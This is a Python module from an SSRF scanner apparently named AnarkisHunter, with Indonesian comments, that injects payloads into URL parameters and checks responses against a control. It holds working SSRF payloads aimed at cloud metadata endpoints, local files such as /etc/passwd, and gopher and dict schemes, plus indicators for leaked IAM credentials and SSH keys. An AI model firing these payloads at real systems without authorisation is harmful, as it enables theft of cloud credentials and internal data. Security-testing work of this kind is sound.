"""
AnarkisHunter — vuln_ssrf.py
==============================
Server-Side Request Forgery detector dengan DIFFERENTIAL verification:
- Baseline response (nilai normal) dibandingkan dengan
- Control response (URL acak yang tidak mungkin ada) vs
- Payload response (localhost / metadata cloud / file://)

Temuan "confirmed" hanya jika indikator internal benar-benar muncul di body.
Temuan "probable" hanya jika response payload BERBEDA dari response control.
Tanpa differential ini, halaman statis apa pun akan menghasilkan puluhan
false positive.

Usage standalone:
    python modules/vuln/vuln_ssrf.py --url "http://target.local/fetch?url=test"
"""

import sys
import re
import time
import uuid
import argparse
from pathlib import Path
from typing import Dict, List, Optional
from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))
from modules.utils.utils_request import HTTPClient, normalize_url
from modules.utils.report import ScanResult


SSRF_PAYLOADS = [
    "http://127.0.0.1",
    "http://127.0.0.1:22",
    "http://127.0.0.1:80",
    "http://127.0.0.1:8080",
    "http://[::1]",
    "http://0.0.0.0",
    "http://0177.0.0.1",       # octal
    "http://2130706433",       # decimal
    "http://169.254.169.254/latest/meta-data/",          # AWS
    "http://169.254.169.254/computeMetadata/v1/",        # GCP (butuh header)
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",          # Alibaba
    "file:///etc/passwd",
    "file:///c:/windows/win.ini",
    "gopher://127.0.0.1:80/_",
    "dict://127.0.0.1:11211/stats",
]

COMMON_SSRF_PARAMS = [
    "url", "uri", "src", "source", "fetch", "image_url", "image", "callback",
    "target", "redirect", "host", "proxy", "preview", "thumbnail",
    "feed", "rss", "xml", "json", "import", "path", "file", "page", "link",
]

# Indikator KUAT: isi internal yang benar-benar ter-reflect
SSRF_INDICATORS = [
    "root:x:0:0", "root:*:0:0", "[extensions]", "for 16-bit app support",
    "ami-id", "instance-id", "iam/security-credentials",
    "computeMetadata", "metadata-flavor", "placement/availability-zone",
    "ssh-rsa", "ssh-ed25519", "127.0.0.1", "localhost",
]

# Payload yang menargetkan metadata / service internal
INTERNAL_PAYLOADS = (
    "169.254.169.254", "metadata.google.internal", "100.100.100.200",
    "127.0.0.1", "localhost", "0.0.0.0", "[::1]", "0177.0.0.1", "2130706433",
)


def inject_param(url: str, param: str, payload: str) -> str:
    parsed = urlparse(url)
    params = dict(parse_qsl(parsed.query, keep_blank_values=True))
    params[param] = payload
    return urlunparse(parsed._replace(query=urlencode(params)))


def _resp_sig(resp):
    """Signature untuk membandingkan dua response secara kasar."""
    if not resp:
        return (None, -1)
    return (resp.status_code, len(resp.content))


def run_ssrf_scan(
    target: str,
    params: Optional[List[str]] = None,
    payloads: Optional[List[str]] = None,
    timeout: int = 12,
    threads: int = 10,
    proxy: Optional[str] = None,
) -> Dict:
    url = normalize_url(target)
    parsed = urlparse(url)
    url_params = list(dict(parse_qsl(parsed.query, keep_blank_values=True)).keys())

    if not params:
        # Prioritaskan parameter yang benar-benar ada di URL.
        params = url_params if url_params else COMMON_SSRF_PARAMS[:12]
    params = list(dict.fromkeys(params))

    payloads = payloads or SSRF_PAYLOADS
    result = {
        "target": url,
        "params_tested": params,
        "total_payloads": len(payloads),
        "vulnerabilities": [],
        "error": None,
    }

    try:
        with HTTPClient(timeout=timeout, threads=threads, proxy=proxy) as client:
            base_resp = client.get(url)
            base_text = base_resp.text[:8000] if base_resp else ""

            for param in params:
                # Nilai control (URL acak) yang nanti dihapus dari body saat
                # membandingkan, supaya parameter yang sekadar me-reflect input
                # tidak dianggap SSRF.
                control_value = f"http://ah-{uuid.uuid4().hex[:10]}.invalid/"
                control_url = inject_param(url, param, control_value)
                control = client.get(control_url)
                control_text = control.text[:8000] if control else ""

                def _normalize(body: str, value: str) -> str:
                    return body.replace(value, "<AH_INPUT>")

                control_norm = _normalize(control_text, control_value)
                base_norm = _normalize(base_text, "")

                for payload in payloads:
                    test_url = inject_param(url, param, payload)
                    resp = client.get(test_url)
                    if not resp:
                        continue
                    text = resp.text[:8000]
                    plain = text
                    text_norm = _normalize(text, payload)

                    # 1) Confirmed: indikator internal muncul dan TIDAK ada di baseline
                    matched = None
                    for ind in SSRF_INDICATORS:
                        if ind not in plain or ind in base_text:
                            continue
                        if ind in payload:
                            # Indikator itu bagian dari input yang kita kirim →
                            # harus muncul JUGA di luar payload (server benar-benar
                            # mengambil konten), kalau tidak itu cuma reflect.
                            if ind in text_norm:
                                matched = ind
                                break
                            continue
                        matched = ind
                        break
                    if matched:
                        result["vulnerabilities"].append({
                            "param": param, "payload": payload,
                            "type": "SSRF — internal content reflected (confirmed)",
                            "evidence": f"Indicator '{matched}' reflected in body (HTTP {resp.status_code})",
                            "url": test_url, "status": resp.status_code,
                            "confidence": 90,
                        })
                        continue

                    # 2) Probable: response BERBEDA dari control/baseline SETELAH
                    #    input yang di-reflect dinormalisasi.
                    if resp.status_code not in {200, 403, 500, 502, 504}:
                        continue
                    same_as_control = (
                        control is not None and text_norm[:2000] == control_norm[:2000]
                    )
                    same_as_base = (
                        base_resp is not None and text[:500] == base_text[:500]
                    )
                    if same_as_control or same_as_base:
                        continue

                    is_internal = any(p in payload for p in INTERNAL_PAYLOADS)
                    is_file = payload.startswith("file://")
                    if is_internal or is_file:
                        result["vulnerabilities"].append({
                            "param": param, "payload": payload,
                            "type": "SSRF — probable (response differs from control)",
                            "evidence": (
                                f"HTTP {resp.status_code}, {len(resp.content)}B vs "
                                f"control HTTP {control.status_code if control else 'N/A'}, "
                                f"{len(control.content) if control else 'N/A'}B"
                            ),
                            "url": test_url, "status": resp.status_code,
                            "confidence": 65,
                        })

    except Exception as e:
        result["error"] = str(e)

    return result


def analyze_ssrf_findings(data: Dict) -> List[ScanResult]:
    findings = []
    best: Dict[tuple, Dict] = {}
    for v in data.get("vulnerabilities", []):
        key = (v["param"], v["type"])
        confidence = v.get("confidence", 65)
        # simpan yang confidence-nya paling tinggi per (param, type)
        if key not in best or confidence > best[key].get("confidence", 0):
            best[key] = v

    for v in best.values():
        confidence = v.get("confidence", 65)
        confirmed = "confirmed" in v["type"]
        findings.append(ScanResult(
            title=f"SSRF on '{v['param']}' — {v['type']}",
            severity="HIGH" if (confirmed or confidence >= 80) else "MEDIUM",
            description=(
                f"Server-Side Request Forgery pada parameter '{v['param']}'. "
                f"Payload: {v['payload']}"
            ),
            url=v["url"],
            evidence=v["evidence"][:500],
            payload=v["payload"],
            recommendation=(
                "Whitelist URL/domain yang boleh di-fetch; block IP private/link-local; "
                "disable redirect; gunakan proxy untuk egress; cek protocol allow-list"
            ),
            owasp="A10",
            module="vuln_ssrf",
            confidence=confidence,
        ))
    return findings


# ─── Standalone ──────────────────────────────────────────────────────────────

if __name__ == "__main__":
    from rich.console import Console
    from rich.table import Table

    console = Console()
    parser = argparse.ArgumentParser(description="AnarkisHunter — SSRF Detector")
    parser.add_argument("--url", required=True, help="Target URL")
    parser.add_argument("--param", nargs="+")
    parser.add_argument("--timeout", type=int, default=12)
    args = parser.parse_args()

    console.print(f"\n[red]🔁 SSRF Scan: [bold]{args.url}[/bold][/red]\n")
    data = run_ssrf_scan(args.url, args.param, timeout=args.timeout)

    if data.get("error"):
        console.print(f"[red]Error: {data['error']}[/red]")
        sys.exit(1)

    console.print(f"[green]Params:[/green] {len(data['params_tested'])}")
    console.print(f"[red]Vulns:[/red] {len(data['vulnerabilities'])}\n")

    if data["vulnerabilities"]:
        t = Table(title="🚨 SSRF Findings", border_style="red")
        t.add_column("Param", style="cyan")
        t.add_column("Type", style="yellow")
        t.add_column("Payload", style="white", overflow="fold")
        t.add_column("Evidence", style="red", overflow="fold")
        for v in data["vulnerabilities"][:20]:
            t.add_row(v["param"], v["type"][:30], v["payload"][:40], v["evidence"][:60])
        console.print(t)
